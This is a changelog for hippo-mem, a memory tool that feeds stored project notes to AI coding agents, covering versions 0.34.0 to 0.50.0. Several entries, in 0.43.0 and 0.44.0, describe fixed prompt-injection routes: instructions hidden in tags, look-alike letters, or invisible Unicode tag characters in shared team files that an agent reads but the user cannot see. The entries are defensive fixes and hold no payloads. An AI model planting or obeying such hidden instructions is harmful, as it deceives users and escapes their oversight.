# Changelog

## 0.50.0

### Changed

- **More of the rules for the whole project at the start of a session, old ones too.** When more notes are stored than fit, a start chose from the 60 newest and took the limits of one module ("must", "never") for rules, while "commit messages are
  in German" counted as a plain fact. Now notes on how work is done (commits, tests, reviews, naming, dependencies, secrets, …) get up to 750 characters of their own behind the others, about 190 tokens once a session, and up to 40 older ones are
  looked at too. In three projects by a stranger 26 of 75 such notes were shown, 11 before, and with 300 later facts in the store 16, before none; every note shown before still is. We had asked for 30 and 20, so both bars were missed by 4. The
  signs are English words. Projects small enough to start with all notes don't change. It takes about 17 ms more at 10,000 notes. Whether agents work better with it is not measured. See [eval/spread](eval/spread/RESULT.md).

### Fixed

- **`hippo-mem history` never lists a value after the one that replaced it.** It went by time alone, and a note accepted in `hippo-mem review` keeps the time it was suggested.
- **`forget --about` and `import --prune` delete only after the "yes" they ask for.** They took "y" as well.

### Corrected

- **"Superseded by" misses most changes in natural wordings, and is often wrong where two things share a tool.** On 80 changes worded by a stranger ("billing is Tobiah's responsibility from today") it came at 3. On 120 pairs that name both the
  old and the new tool it came at 18 of 60 true changes, and at 22 of 60 where one thing moved and the note is about another. Our earlier, far better figures were from pairs by the author of the patterns. Three tries with better patterns missed
  the bars we had set and are not in. Both notes are shown with their dates in any case. See [eval/falsemarks](eval/falsemarks/RESULT.md).

## 0.49.0

### Fixed

- **A message that hippo-mem saved brought no other note.** Its own copy was the best match and pushed the rest out: "We never do production releases on Mondays" was saved, and the stored "Production releases happen on Tuesdays and Thursdays"
  was not shown. The prompt hook now leaves out what it has just saved and shows what else fits.

### Corrected

- **Temporary instructions ("for now, skip the e2e tests") are recognised less well than the docs said.** On 160 messages by a writer who did not know the rules, 23 of 70 were kept, and 14 of 37 kept ones were tasks for once. A better rule missed
  its bar and is not in.

## 0.48.0

### Added

- **Going back to an earlier choice is noticed.** With "we use npm" saved and "we use pnpm" after it, saving "we use npm" again was answered only with "already known", and pnpm went on looking like the newest. The reply to the agent now names
  the later note and asks which of the two holds. Of 452 notes of three test projects, each saved once more, 39 named a later one, and about 15 of those were real changes by our own reading: so it is asked, not done.

### Changed

- **Importing notes that have keys is much faster where a project has thousands of them.** Every lookup of a key read all the live memories of the project. An export of 5,000 such notes, imported in an empty folder, took 2.0
  seconds with 0.46.0 and 3.7 with 0.47.0, and now takes 0.3. Imported again it took 4.2 and 8.5, and now takes 0.2. In a repository, each new note is still checked against the files there, about 1 ms each.

### Fixed

- **`hippo-mem setup`, run again, took out the arguments you had added to the server** (`serve --db /path/my.db`, `--no-model`). The agent then read the usual database, and the memories in yours seemed gone. They stay now, for every
  agent, unless the server could not start with them; for Claude Code they always did. To repair it, take them from the `.hippo-backup` beside the changed file. `setup --db` now says that the option is not passed on to the agent.

## 0.47.0

### Fixed

- **With `HIPPO_NAMESPACE` set but empty, or `-n ""`, memories were saved where no project shows them.** A blank name now counts as none, so the repository's own is used. What was saved that way is listed by
  `hippo-mem stats` as `""`, and `hippo-mem project move --from ""`, run in the project, brings it back.
- **An import could bring back what you had replaced, as if it held now.** A `CLAUDE.md` that still said the old thing, or an export from before the change, put the old text beside the new one, and above it in a recall. Such notes
  are now left out and named, with what holds in their place; `--again` saves them all the same. So far only an older value of a key was kept out, from an export; that stays so, also with `--again`.
- **`hippo-mem history <words>` showed one memory and said nothing of the others that matched.** Where several do, they are now named, those with earlier values first, each with the command that shows it. One
  clear match, a number or a key is shown as before. With `--json`, `lines` is as before and `others` has the rest.
- **A team file that had lost lines was never refilled, and was said to be up to date.** `team sync` and `team status` now name the shared memories that have no line in the file, and `team share <id>` writes the
  line again. A sync alone writes nothing back, as somebody may have taken it out. A memory that a teammate deleted or unshared is marked so in the file, and stays removed.
- **A store that could only be read could not be read.** With a read-only `HIPPO_HOME`, `export`, `list` and `recall` failed, saying that nothing is saved. These, `history`, `show`, `me` and `stats` now read it,
  with one line on stderr, and the session-start and prompt hooks give their notes; the session is told that nothing is saved. What writes fails as before.

## 0.46.0

### Fixed

- **The message to a renamed project whose name a third has by now** gave a command that joined the two. It now names the other repository, says if that is gone, and gives the commands that list the memories and take over one.
- **`hippo-mem project use <name>` says so when another repository has that name**, as each is then shown what the other saves.

## 0.45.0

### Fixed

- **A repository got the memories of another one that was in its folder before.** Deleting `app` and cloning something else as `app` gave the new project's agent the old one's notes. Where both have an `origin`, and
  they differ, the old one's are no longer shown, nor its confirmed rules written there. You are told once per folder how many there are, with the command that takes them over if it is the same project after all, such as one cloned
  again from a new address (`hippo-mem project use <name>`). If you only made `.git` anew, your memories stay. A repository that comes back to its folder has its memories again.
  A project that you renamed keeps its memories when another takes its old folder. If a third has taken its name by then, it is told where they are, but the command in that message (`project use`) would join the two:
  use `hippo-mem project`, then `hippo-mem project move <id>`, for its own.
  Not mended: where one or both have no `origin`, and stores in which it has already happened ([what to do](docs/how-it-works.md#which-project-a-folder-is)).

## 0.44.0

Mostly faults that a third trial met in 0.43.0 and older. Update if you use team files that others write.

**Not mended yet:** a repository that you make or clone in a folder where another one was before still gets that one's memories, and your agent is given them. If you had two in one folder, run in the newer one
`hippo-mem list --limit 1000` (without the limit it shows the newest 20), and `hippo-mem forget <id>... --with-older` for the notes that are not its own. To keep them, run `hippo-mem export > old.jsonl` first. That file
holds the notes of both, and importing it gives them their old project name again, so take out what you don't want before you do. `hippo-mem project use` does not part them. A rule that tells them apart is being tested: its first versions could hide your own notes after a restore, or join copies of a project.

### Fixed

- **An instruction in a tag was given to the agent unmarked**, also from a teammate's file. Tags are now checked as text and keys are, also with their words joined by `-` or `_`, and so is the line they make together. Cyrillic and Greek letters in a Latin word are
  read as what they look like. `hippo-mem scan` finds such notes in older
  stores. A playbook with such a name was listed without a mark, and a project or folder with such a name was repeated as it is.
- **Deleting from a page that was out of date said ok and removed only the old version.** The page now shows what the memory says since, for delete, edit, share and "still true", and you choose; what you had written in an
  edit stays. `hippo-mem forget <id>` and the MCP tool delete nothing when the id was replaced, and show what holds now. To delete only the old version: `--with-older`, or `older: "delete"`.
- **Keys and tags had no size limit**, and `recall` with a budget of 100 tokens could return 149,000 characters. A key now has up to 200 characters and a tag 100, with up to 20 tags; more is refused, or cut by an import, which says so.
  The budget counts labels too ([limits](docs/how-it-works.md)).
- **The page's edit took more than the 20,000 characters that `remember` takes.** It is one limit now.
- **The MCP tools passed over fields they do not have:** `expire` instead of `expires` kept a note for good. `remember` and `forget` now do nothing and say which field was meant, if passing over it changes the meaning; any other unknown field is
  named under the reply. An unknown `scope` is an error, and so is a `forget` whose `id` and `key` do not belong together.
- **`import` of a folder in a git repository read only agents' instruction files**, so a folder of notes kept in git gave "no notes found". A folder you name inside a repository is now read whole, as is the root of
  a notes vault. At the root of a code repository the rule stays, what is left is counted and named, and `--all` reads it.
- **A file with a space in its name was never marked outdated** when it was deleted (`my dir/run.sh` in backticks), and `lint` did not name it. Notes saved before this are not looked at again.
- **UTF-16 and Latin-1 files were imported as garbled text.** UTF-16 with its byte-order mark is read; other encodings are left out by name, with how to convert them.
- **`--expires 2027-02-30` meant 2 March.** A date that no calendar has is an error; in an imported note it is ignored and the note kept.
- **`forget --about ""` did nothing and said nothing.** On the command line an empty or blank `--about`, question, search or `--into` is an error that says what to give.
- **A copy of `memory.db` alone lacked the newest notes**, which are in `memory.db-wal`. A running server now copies them in a few seconds after the last save, and the docs say how to back up and move the store.
- **A replaced value could hold again for one teammate, beside the value that holds for the other:** where a teammate had deleted the last of two replacements under one key, undoing the one before left the deleted value
  live for whoever wrote it. The value from before both holds now, for both.
- **A teammate's undo could leave your own newer value replaced:** you had a private value under a key, a teammate replaced theirs with a newer one, which replaced yours, and then took that back. You
  got their older value, and yours stayed only in `history`. Yours holds again now.
- **What `capture` saves in a memory's place takes its key**, as `--replaces` does since 0.43.0. Before, a later `remember --key` left the captured value live beside the new one.

## 0.43.0

Faults that a second trial met in 0.42.0 and older. Update if you use hippo-mem in repositories that are not yours: a shared team file could hold text that you don't see and your agent reads.

### Fixed

- **A note from a cloned repository could rewrite your screen, or tell your agent what you could not see:** escape sequences and invisible characters, such as a command spelled in Unicode's tag characters, were
  stored, printed and given to the session. Control characters and invisible (default-ignorable) ones are now removed from what is saved or read in, and from what is shown of what an older version stored,
  error messages included. Joiners, variation selectors, the flags of England, Scotland and Wales and the direction marks LRM, RLM and ALM stay in the scripts and emoji that use them; zero-width spaces and
  soft hyphens go, as at import ([the rules](docs/how-it-works.md)). Project names and the lines of a team file are stored as they are and cleaned where they are shown.
- **`remember --replaces` (and `replaces` in MCP) lost the key**, so that a later save under the key left two values holding. The new note takes the key of the one it replaces, unless you give one.
- **An edit that only added a final full stop or changed spaces was dropped** while the page said "Saved". What replaces a note now takes effect; only the very same text is "already known".
- **`forget --about` did not find notes that had ended**, which `recall` still showed, nor those waiting for review. It now lists them, and says which they are.
- **An agent could read, replace and delete a note that another session had saved for itself only**, with the
  same `key`, with `replaces` or with `forget`, over stdio (also in 0.42.0) as over HTTP. That is closed for
  Claude Code on macOS and Linux and over HTTP. For other agents, and for Claude Code on Windows, it is closed
  by key only: a server there can't be sure which session it serves, so a note named by its number, also a
  guessed one, can still be replaced or forgotten, and the reply to a replacement quotes it.
  Where it is closed, such a note is for other sessions as if it were not there, and its key is free. So a note
  for a session and a lasting one under the same key can both stand, the session's marked `(this session only)`
  there. After a restart, an HTTP server or one without hooks no longer lists or recalls the session notes
  saved before. `hippo-mem list`, `forget` and the page still see and delete all.
- **With `review on`, an agent's `import` was saved at once** and could replace a keyed value. It is now
  refused in an agent's shell, with the command to run yourself; `--dry-run` still shows what it would save.
- **With `review on`, `consolidate` saved what the model wrote down without asking.** It is refused in an
  agent's shell, and saves nothing when it runs by itself after a session.
- **`serve --http` gave every client every other client's session-only notes.** Each MCP session now has a
  session of its own; a client that sends none sees no session-only note and can save none. Notes that hooks
  saved for a session are no longer recalled over HTTP.
- **`uninstall` took more than `setup` had put in:** an empty hook list of yours (and `hooks` with it), an empty
  `AGENTS.md`, the mark at the start of Codex's `config.toml`, a missing final newline. Where the file is still
  exactly as setup left it, it is now as it was before, byte for byte. After any other change only hippo-mem's
  entries are taken out, as before. `setup --no-hooks` after `setup` gives a file of hooks back the same way.

## 0.42.0

Mostly faults that somebody new to hippo-mem met in 0.41.0. The first three could hide or delete a note that you need.

### Fixed

- **`tidy --apply` merged different facts, and your agent then got the wrong one:** "Deploy with ./scripts/deploy.sh" with "Roll back with ./scripts/deploy.sh --undo", the EU cluster with
  the US cluster, Acme's invoices with Globex's. It now merges by itself only the same text, character for character, but for white space at the very end; only in a single line with no
  backtick, tab or leading space are runs of spaces also taken as one and one final full stop ignored. Anything else is a proposal: asked one by one in a terminal, or merged by number with
  `tidy --merge`. The page's Clean up follows the same rule. **If you have run `tidy --apply` before,** `hippo-mem tidy --all --merged` lists what was merged and into what, and `tidy --undo`
  brings all of it back.
- **Saving dropped a note as "already known"** when it differed from another only in what hippo did not read: "before" and "after", `[a-z]` and `{a-z}`, `save!` and `save`, "5 M" and "5 m",
  a moved comma. A note is now "already known" only when it is the same text, character for character, but for white space at the very end; only in a single line with no backtick, tab or
  leading space are runs of spaces also taken as one and one final full stop ignored. Anything else is stored, and the reply names a near one where it finds one. **So rewordings are stored too:** the same fact
  with another capital, comma, article, hyphen or word is a second note, until the agent puts one in place of the other (`replaces`) or you merge them with `tidy`, which proposes the ones
  whose words are close.
- **`hippo-mem forget <id>` deleted a note of another project,** for the whole team where it was shared, and said only "forgot". It now says whose the note is and asks in a terminal, and
  otherwise deletes nothing and gives the `--namespace` command, with the
  `--db`, `--restore` and `--with-older` you gave. `rules --add` and `--remove` do the same, and so does `tidy --all --merge` with another project's note.
- **`capture past` could file a fact from an old session as history** behind a note about something else, where one name differed. Such pairs, and
  one with a word or two changed for others (another customer, region, day or direction), now go to the model's question.
- **Imported notes were never marked "may be outdated".** `import` now records the files, scripts and tools that a note names and that are there at that time. For notes imported before,
  run `hippo-mem import` again in the project: what is there then is watched from then on. What had gone by then is not reported.
  Lines that 0.41.0 skipped because another note said nearly the same come in as notes of their own then; `hippo-mem tidy` proposes those it finds.
- **A prompt such as "Remember that the deploy token is ..." saved nothing and said nothing.** It now says that it did not save all of the message, without repeating any of it.
- **An `--expires` day that has passed, and an empty `--key`, were accepted.** Both are refused, also by the `remember` tool. An import keeps a note with an empty key, without the key, as before.
- **A database that can't be written to or opened failed with an SQLite error code.** The error now says which file and what to make writable, on the command line, in the hooks and from the
  server's tools, and `hippo-mem doctor` fails. A folder that can't be made for `--db` is named.
- **A `--model`, `--reranker` or `--encoder` path that is not there was taken for a name on Hugging Face and asked for there.** What begins with `/`, `./`, `../` or `~`, has a drive letter or
  backslashes, or more than one `/`, is now taken as a path and never asked for. Two parts such as `models/gte-small` are also how Hugging Face names a model, and are still asked for there:
  name a relative folder as `./models/gte-small`.
- **The docs said that close matches are marked as possibly not answering.** An agent's `recall` gets them without a mark.
- **A session start could say nothing of a rule that was taken back,** where your own instruction files had the same words in any order: "to staging before production" counted as "to
  production before staging", and so did swapped numbers, `>=` and `<=` or `-v` and `+v`. A taken-back rule is now named whatever those files say.
- **It called a rule withdrawn that you still have confirmed** in another case or with a final period, or for all files where the copy taken back was for some only.
- **"These no longer hold, whatever a rule file read before says" read as if it overruled your own `CLAUDE.md`.** The heading now says only that the lines are no longer among your confirmed
  rules in hippo's rule file, and that your own instruction files stand as they are.

### Added

- **`hippo-mem lint` for CI and commit hooks.** `--check` ends with 1 if there are lines to look at and with 2 if lines could not be checked (a shallow clone, no git) or the command failed.
  `--json` gives each name with its file, line, kind and the commit that removed it, and what was not checked. `<!-- hippo-lint-ignore -->` silences a line that is right as it stands. What it
  warns about is unchanged ([details](docs/cli.md#check-your-notes-files)).

### Changed

- **`capture on`, `resume` and `never --remove` are refused in an agent's shell,** as `review accept` is: each lets more be saved or sent. The message gives the command to run in a terminal of your
  own. `capture off`, `capture status`, `pause` and adding a word work there as before.
- **`hippo-mem recall` shows the closest memories when nothing matches,** under "no memory matches; the closest", where it said `no memory`. `--json` and the exit status are as before.

## 0.41.0

### Added

- **`hippo-mem lint`** reads `CLAUDE.md`, `AGENTS.md` and rules folders where
  they are and says which committed lines name a file or folder, or a script of
  the same folder, that has gone since the line was written, and when Claude
  Code's `MEMORY.md` is longer than is loaded. It changes nothing. In a blind
  test on 24 made-up repositories all 43 warnings were right, the 8 healthy ones
  got none, and it found 43 of 67 outdated lines; real notes will likely show
  less. Fixes since then make it quieter (42 on the same repositories, all right). ctxlint and agentslint check such files too
  ([details](docs/how-it-works.md#notes-files)).

### Fixed

- **A session start while another process held the write lock could leave a rule that the team had taken back in your rule file, and say nothing,** so that the agent, which had read the file,
  still followed it. The start now names such rules as no longer holding. Under such a lock one that you also have as a rule for all projects in slightly other words, or in a
  longer line of `CLAUDE.md`, can still be named by mistake.
- **A rule taken back was named as no longer holding although you have it in your own `CLAUDE.md` or rules,** in the same words. It is no longer named then.
- **After a compaction or `/clear` a known mistake was not stopped again** where another process held the write lock and the team's file had changed (0.40.0).
- **A lock of a tenth of a second could make a session start or a prompt skip** the facts read from the manifests, or answer without writing a changed team file down: a hook that found another
  process writing gave each write 50 ms. A hook now has 300 ms for all of them together. With the lock held a session start takes 0.3 s with 1,000 notes and 0.8 s with 50,000, a prompt 0.5 s
  and 1.2 s.
- **A compaction or `/clear` waited 5 s under a held lock where no known mistake had ever been stopped,** to make a table with nothing in it.

## 0.40.0

### Fixed

- **The session-start and prompt hooks and `hippo-mem recall` and `list` could show a note that the team's file had deleted or replaced** while another process held the write lock, after waiting
  for it: 15 s for a session start, which is all the time Claude Code gives that hook, 5 s for a prompt and 15 s for the commands. They now answer from a copy of the database that has the file
  taken in, in 0.2 s with 1,000 notes and about 1 s with 50,000. A prompt that states something to save still waits up to 8 s to save it, and gets no notes that once
  ([details](docs/how-it-works.md#a-locked-database)).
- **A session start waited 10 s while another process held the write lock,** with or without a team file, to write down the project's facts and what is told once. A hook now gives such writes 50 to
  200 ms and leaves them to a later one: 0.2 s. After a compaction or `/clear` it can still wait 5 s, in a project with a note on a known mistake, so that the mistake is stopped again.
  The price: under a lock of a tenth of a second or more, a start can lack the "Stack" line, and a confirmed rule that the team's file has just deleted can stay in the rule file Claude Code
  loads until the next message, where 0.39.0 removed it at once under a short lock.
- **The look after an edit and the check before a command could show a note that the team's file had deleted or replaced,** where nothing had taken the file in yet. They now leave such a note out.

## 0.39.0

### Fixed

- **`recall` and `list` waited about 15 s when a changed team file had to be taken in while another process held the write lock,** and then answered from what was there before, notes that
  the file had deleted or replaced included. They now answer from a copy of the database in memory that has the file taken in: nothing the file deletes or replaces is shown, notes that
  are new in it are left out and the reply says so, and the database takes the file in at a later call. About half a second in place of 15 s with up to 10,000 notes by keywords; with 50,000 notes and the models, 1 s for `list` and 1.5 s for `recall`. The copy
  takes memory: with those 50,000 notes the server grew from 457 MB to 710-760 MB and stayed there
  ([details](docs/how-it-works.md#a-locked-database)).
- **A session-only note saved before the first hook had noted the session went out of view** once it did, as the server then followed Claude Code to its session (0.38.0; 0.37.0 kept showing
  it). Such notes now go to the session the server was started for, at its next call or as it ends.
  Not those of a server that is killed first, of one started with `--continue` or `--resume`, or saves that wait for your yes in review mode ([details](docs/how-it-works.md#server-session)).

## 0.38.0

### Fixed

- **The MCP server stayed with the first session after `/clear`.** Claude Code's server runs on when `/clear` begins a new session, so the server went on with the old one's: a
  `recall` showed its session-only notes to the new session, new ones were saved to it, and with `HIPPO_WIDE_RECALL=on` notes were left out that the new session had never seen. The server
  now follows the Claude Code process that started it to the session it is in, after `/clear` and `/resume` (Claude Code 2.1.214 or newer on macOS and Linux, with hooks, without a wrapper
  between). Everywhere else it does as 0.37.0 did, and after `/branch` it stays with the session before ([details](docs/how-it-works.md#server-session)).
- **`recall` could wait 20 s and more, or fail with "database is locked", while another process held the write lock.** 20 s when a hook or a command had saved a note since the last search: 15 s to
  store the sentence encoders' vector of it (the search then went without those encoders), and 5 s on the note for `hippo-mem last`, which every reply waited for. Telling project news added 15 s
  the same way, and a note without the embedding model's vector made the `recall` fail after 30 s. Each of these now gets 200 ms and is put off, and the search uses the vectors either way:
  under 1.5 s in the same trials. `list` waited the 5 s too. A `recall` still waits when a changed team file has to be taken in ([details](docs/how-it-works.md#a-locked-database)).

## 0.37.0

### Corrected

- **Published figures on "tasks done as decided" in small projects say less than they seem to.** This is about 49% against 32% (0.34.0), the runs with Claude Sonnet 5.6 and those of
  `--newest-notes` (0.35.0), and the "no gain" of `--first-note`. Nearly all decisions in that test had been put off for later, and the task did not say that the time had come. An agent that
  left the decision out and said so was counted as "not done", which is often the right thing to do. How far this moves the differences is not known.
  Starting with all notes stays the default: on sde-bench, which does not have this fault, it got 68 of 81 against 53 with Haiku (a loaded `CLAUDE.md` 69), though in a
  larger project (about 320 notes) and with the limit at 24,000 tokens, not 4,000. Figures about which notes were in view, about
  questions answered and about sde-bench are not touched ([details](docs/benchmarks.md#put-off)).

### Known faults

- **`recall` ignores the other wordings (`also`) when it is asked for more than ten notes and something matches.** The tool's description tells the agent to always give two to
  four, and does not say this. Such a reply holds the best notes for `query` alone. In 20 sessions on projects of 5,000 notes, 64 of the 68 such calls
  went that way, and in 7 of the 20 a note that was needed never came. Up to ten notes `also` is used. **By default this is still so**; the option below changes it.
- Two more things the description does not say of such calls: `k` ends at 50, and when nothing matches the reply holds about 500 tokens of the closest notes
  whatever `k` is (14 notes for `k: 30`). [docs/cli.md](docs/cli.md#mcp-tools) now says all three.

### Added

- `HIPPO_WIDE_RECALL=on` for the MCP server, an option for large projects, **off by default because it missed the main bar of its blind test**. With it a `recall` for more than
  ten notes uses the other wordings too, and brings up to three more notes of the conversation most of its notes are from. `hippo-mem doctor` says when it is on.
  - **Blind test, about 2,500 notes:** every needed note reached the session in 85 of 88 tasks against 80, +5.7 points (95%: 0.0 to +12.5); the lower end had to be above 0.
    It shows no gain in tasks done: 50 of 88 against 47, a line that says little, because in 56 of the 69 cases not done with every note in view the developer had put the decision off "for
    later", and the agent left it out and said so ([why](eval/arrive/blind/LOST.md)). The bar on near misses could not be judged; the others held ([result](eval/arrive/blind/RESULT.md)).
  - **Larger gains were counted only on projects used while it was made, by asking recorded searches again:** sessions with every needed note 121 of 140 instead of 95 with 2,000
    notes, 80 instead of 35 with 5,000, 57 instead of 21 with 10,000. More than about 2,500 notes was not tested blind. At 5,000 and at 10,000 it lost more than a third as many
    needed notes as it won (36% each), more than its own bar allows for a size by itself.
  - It takes 3.2 to 4.3 ms more a search at 10,000 notes ([docs](docs/configuration.md#wide-recall), [record](eval/arrive/PLAN.md)).

### Changed

- The MCP server compares a question with the notes on several cores at once. With 10,000 notes a `recall` for more than ten takes about 4 ms less than in 0.35.0 (92 to 98 ms
  against 97 to 103). The replies are the same.

## 0.36.0

- Fixed: hippo-mem stopped right after a deletion or a masking, before it had
  emptied the write-ahead log, left the old text there with nobody to do it.
  What it has to do is now noted before the commit, and the next start does it.
- Fixed: `scan --apply` did not look at saves that wait for your yes, at the
  index of past sessions or at a team's file. It masks the first, deletes the
  index if it holds one (it is built again, with what the patterns recognise
  masked), and says when a team's file holds what looks like a secret, which it
  does not rewrite, and who can take the line out: you, or the teammate who wrote
  it.
- Fixed: `forget --restore` of a note saved under a `manifest.` key of your own
  left its text in the database's files (also in 0.35.0), and `forget --about`
  did not find such a note. What hippo-mem read from your manifests is told
  apart by who wrote it, not by its key.
- When the team's file cannot be written, hippo-mem says that what you forgot
  is still in it until the next sync.
- `forget` says where the text may still be, only where that applies: in the
  transcripts of past sessions, in git history of a team's file, in facts model
  mode made from it and in saves that wait on the same subject, with the command
  for the last two. The memory page shows the same lines, and the `forget` tool
  tells the agent the same in short. After `forget --about`, the general line on
  copies elsewhere leaves out what these lines have said.
- New page: [what forgetting clears, and what it doesn't](docs/forgetting.md).

## 0.35.0

*Later correction: the "done as decided" figures of small projects below say less than they seem to ([why](docs/benchmarks.md#put-off)).*

### Added

- **`hippo-mem setup claude-code --newest-notes`: just over the limit of all notes, a session starts with the newest conversations instead of the brief.** Off by
  default. It holds where a project's notes take more than 4,000 tokens and no more than 8,000 (the limit of `--all-notes` and twice that); below, a session has all notes, above, the
  brief. **A session cost 17 to 21% more** with Claude Haiku 5.5, the only model of the test. In 568 sessions agents did what had been decided in 52% against 30% where the decision was among the newest
  (+22.5 points, 95%: +11.1 to +34.3; bar +5) and in 32% against 26% where it was old and left out (+5.6, +1.8 to +10.0; bar -5, the range not below -15). Both bars were held, but it is no blind test:
  the projects had been used before, all had 80 to 89 notes, just over the limit, and about 15 lines of results were read before the run was over (nothing was changed because of it)
  ([docs](docs/configuration.md#newest-notes), [record](eval/small/edgetest/README.md)).
  - With Claude Sonnet 5.6 no clear gain, at 11 to 14% more a session: 26 of 36 tasks against 25 with the decision left out, 27 against 23 with it in view. One session each way, too few to
    tell such differences from chance; Sonnet searched in every session ([record](eval/small/edgetest/SONNET.md)).
  - A conversation is as new as its last note. Older notes with a key that the brief would show stay, within the limit; the tests had no such notes.
  - If the newest conversations that fit hold fewer notes than the brief shows, a session starts with the brief, and the start, `doctor`, `setup` and `last` say why.
  - The first line says how many notes are not there. `setup`, `doctor` and `last` say how many of how many a session starts with.
  - `HIPPO_NEWEST_NOTES=0`, for example in one project's settings, wins over the hooks. **Turn it off before you go back to 0.34.0 or older**
    (`--newest-notes=false`): those don't know the option, and a session starts without the brief until you run
    `hippo-mem setup claude-code` with the old version.

### Fixed

- **Text you had forgotten or masked could stay on disk in an index snapshot** (`memory.db-index/`, for a project with 200 or more memories), from
  0.11.2, which began deleting snapshots with a memory, to 0.34.0.
  - A process that was building a snapshot while you ran `forget`, or `scan --apply` masked a memory, could write it after the old one was deleted.
    A build takes a fraction of a second at 10,000 memories. **With an `import` into the same project it was the whole time the import ran:** a `forget` at any
    moment of it left the words of the forgotten memory in the file (3 of 3 tries). A memory moved to another project's name stayed in
    the first name's snapshot when forgotten later, and a write that was killed left its temporary file for an hour or more.
  - The text stayed until that project's snapshot was next written, which may be never for one you don't open again. hippo-mem did not show it: a
    snapshot is checked against the database. It is readable only by you, like the database.
  - Now a snapshot is written only if nothing was deleted since its memories were read, and this version deletes, the first time it opens the
    database, every snapshot it will not read again, so what older versions left goes. Nothing to do; to remove it without upgrading, delete the
    `memory.db-index` folder (it is rebuilt).
  - A temporary file of the team's file, left by a killed write, is deleted at the next write.
- The first search of a large store takes much less processor time: with 10,000 notes 0.5 s where it took 1.2 (after an upgrade or a `forget`), and
  keyword search without the models, which does it every time, 0.2 s where it took 0.9. To tell whether a number is a version, hippo-mem went
  through its list of tools for every word of every note. What it finds is the same. Later searches were quick before and are unchanged.
- `doctor` with `--first-note` on a disk without sockets (exFAT) says that no socket can be made there. It said that no server of the project took
  questions.
- `setup --dry-run` for all agents says what `--first-note` and `--all-notes` would do.
- A dead link in the record of a study, and tests that failed now and then because a time or an id held the digits they looked for. A test
  now follows the links in the README, `docs` and `eval`.

### Measured

- **`--first-note`, second blind test: it missed one bar and stays off by default.** 42 new projects, 504 tasks. Needed parts of earlier decisions in view
  went from 49 to 68% with about 680 notes in the store (+19.4 points, 95%: +14.9 to +23.9) and from 44 to 67% with about 1,680 (+22.4, +18.1 to +26.7). The missed
  bar: at most 1,500 characters of notes at a task; there were up to 1,975. Just above the limit of all notes the gain was +6.1 (+2.0 to +10.2), with 13 of 42
  projects worse. About notes in view, not about tasks agents solve ([record](eval/first/blind2/RESULT.md)).
- **With Claude Sonnet 5.6, starting with all notes made no difference in small projects.** 27 of 36 tasks were done as decided with all notes and 27
  without, at the same price; Sonnet searched the notes itself in every session. The gain that 0.34.0 names (49% against 32%) was measured
  with Claude Haiku 5.5, which seldom searches. All 71 tasks with all notes: Sonnet 53, Haiku 49% of its sessions. One session each on projects used
  before, so an observation and no blind test. A loaded `CLAUDE.md` with the same notes got 27 of the 36 too, no memory at all 0.
  With 685 notes in the project hippo-mem's default got 24 and the file 23, at $0.108 and $0.235 a session with a cold prompt cache; with a warm one the file would be the cheaper ([docs](docs/benchmarks.md#small-projects-with-all-notes), [record](eval/models/PLAN.md)).
- Clearer words in the notes and a line above them, both meant to have agents follow more of what they see, changed nothing and are not in hippo-mem
  ([docs](docs/how-it-works.md#tried-measured-not-shipped)).

## 0.34.0

*Later correction: the "done as decided" figures of small projects below say less than they seem to ([why](docs/benchmarks.md#put-off)).*

### Changed

- **Claude Code: while a project's notes fit 4,000 tokens, a session starts with all of them.** `hippo-mem setup claude-code` sets it up, with
  two more session start hooks. In a test on 20 invented projects, agents did what an earlier conversation had decided in 49% of 213 sessions, against 32%
  where hippo-mem chose the notes with `--first-note` (+16.4 points, 95%: +8.7 to +24.8), at 5% more a session. That setting is off by default; what 0.33.0
  did by default got 21 of the 71 tasks in one session each, `--first-note` 23, all notes 37. A loaded `CLAUDE.md` with the same notes
  did as well (36 of 71 tasks, all notes 37). It was one model, Claude Haiku 5.5, and the largest project took 2,842 tokens: from 2,900 to 4,000 the limit
  rests on the price ([docs](docs/configuration.md#all-notes), [test](eval/small/test/README.md)).
  - **If you are set up already, nothing changes until you run `setup` again**, and then it says so. A number set with `--all-notes` stays.
  - **Off:** `hippo-mem setup claude-code --all-notes 0`, which later setups now keep. Before, it was not written down: if you had turned it
    off, do so once more. `HIPPO_ALL_NOTES=0`, for example in one project's settings, wins over the hooks.
  - One note over the limit, and a session starts with the brief as before. `hippo-mem doctor` says how near a project is, and what would hold
    all its notes; `hippo-mem last` says what the session began with. `doctor` also says if the hooks are from an earlier version.
  - Notes for certain files still wait until you edit one, and those that read like instructions stay out. Neither counts against the limit, and `doctor`,
    `setup` and `last` say how many there are.
  - The plugin and other agents start with the brief, as before.

### Added

- **`hippo-mem setup claude-code --first-note`: the running server chooses the notes that come with a message** (Claude Code on macOS and
  Linux). **It is off by default, because it missed its bar.** On six new projects, 17 points more of the needed parts of earlier decisions
  came into view (37 to 55% with 679 notes, 32 to 49% with 1,679) and 10 and 11 more of 72 tasks had all parts that a note says. That is above the
  10 points asked for, but the range reaches down to 3.8 and 2.4 points, where we had asked for more than 4, and one project of the six (two with the larger store) got a
  little worse. Fewer notes came at messages that ask for nothing, and with the server loaded the hook's median time stayed within 6 ms (up to 27 ms more while it loads or hangs)
  ([record](eval/first/blind/RESULT.md)). That is about notes in view. In sessions on small projects (16 to 54 notes)
  no gain in what agents do was shown: right in 23 of 71 tasks, 21 without it (+2.8 points, -6.8 to +12.5; [record](eval/small/test/README.md)). **In scripts (`claude -p`), or if you send the first message at once, that message gets the hook's own choice as before:** the
  server is still loading (it can choose about 0.2 to 0.3 seconds after its start). In the test every message waited for it. `--first-note=false` turns it off again; `hippo-mem doctor` says whether the server chooses and `hippo-mem last` at how many messages it did.
  What it costs in memory and when the hook chooses alone: [docs](docs/configuration.md#first-note).
- Off, nothing of it is loaded or opened, and what the hooks print is the same as in 0.33.0.
- **Turn it off before you go back to 0.33.0 or older** (`hippo-mem setup claude-code --first-note=false`): those don't know the option, and
  with it in the hook no notes come with a message.
- `hippo-mem doctor` checks the sentence encoders' files and names one that is damaged, with what to do. Before, it said "on disk".

### Fixed

- `hippo-mem setup claude-code` ended in a panic if `.claude.json` was JSON of another form than Claude Code writes (`[]`,
  `{"mcpServers": []}`). It now says what is wrong with the file, leaves it as it is and exits with 1; `doctor` says it too.
- `setup` no longer writes over what stands in an agent's file where the servers or hooks belong, if it is not a map of them and not
  empty (`null`, `[]`). It names the file and the key and exits with 1.
- The same for one event of the hooks: with `{"hooks": {"SessionStart": "x"}}` setup said that all was done, without that hook in it,
  and for Cursor `doctor` said "ok".
- `doctor` names a `.claude.json` that is broken also where nothing of hippo-mem is set up in Claude Code. What `setup` and
  `uninstall --dry-run` say beforehand takes such a file into account.
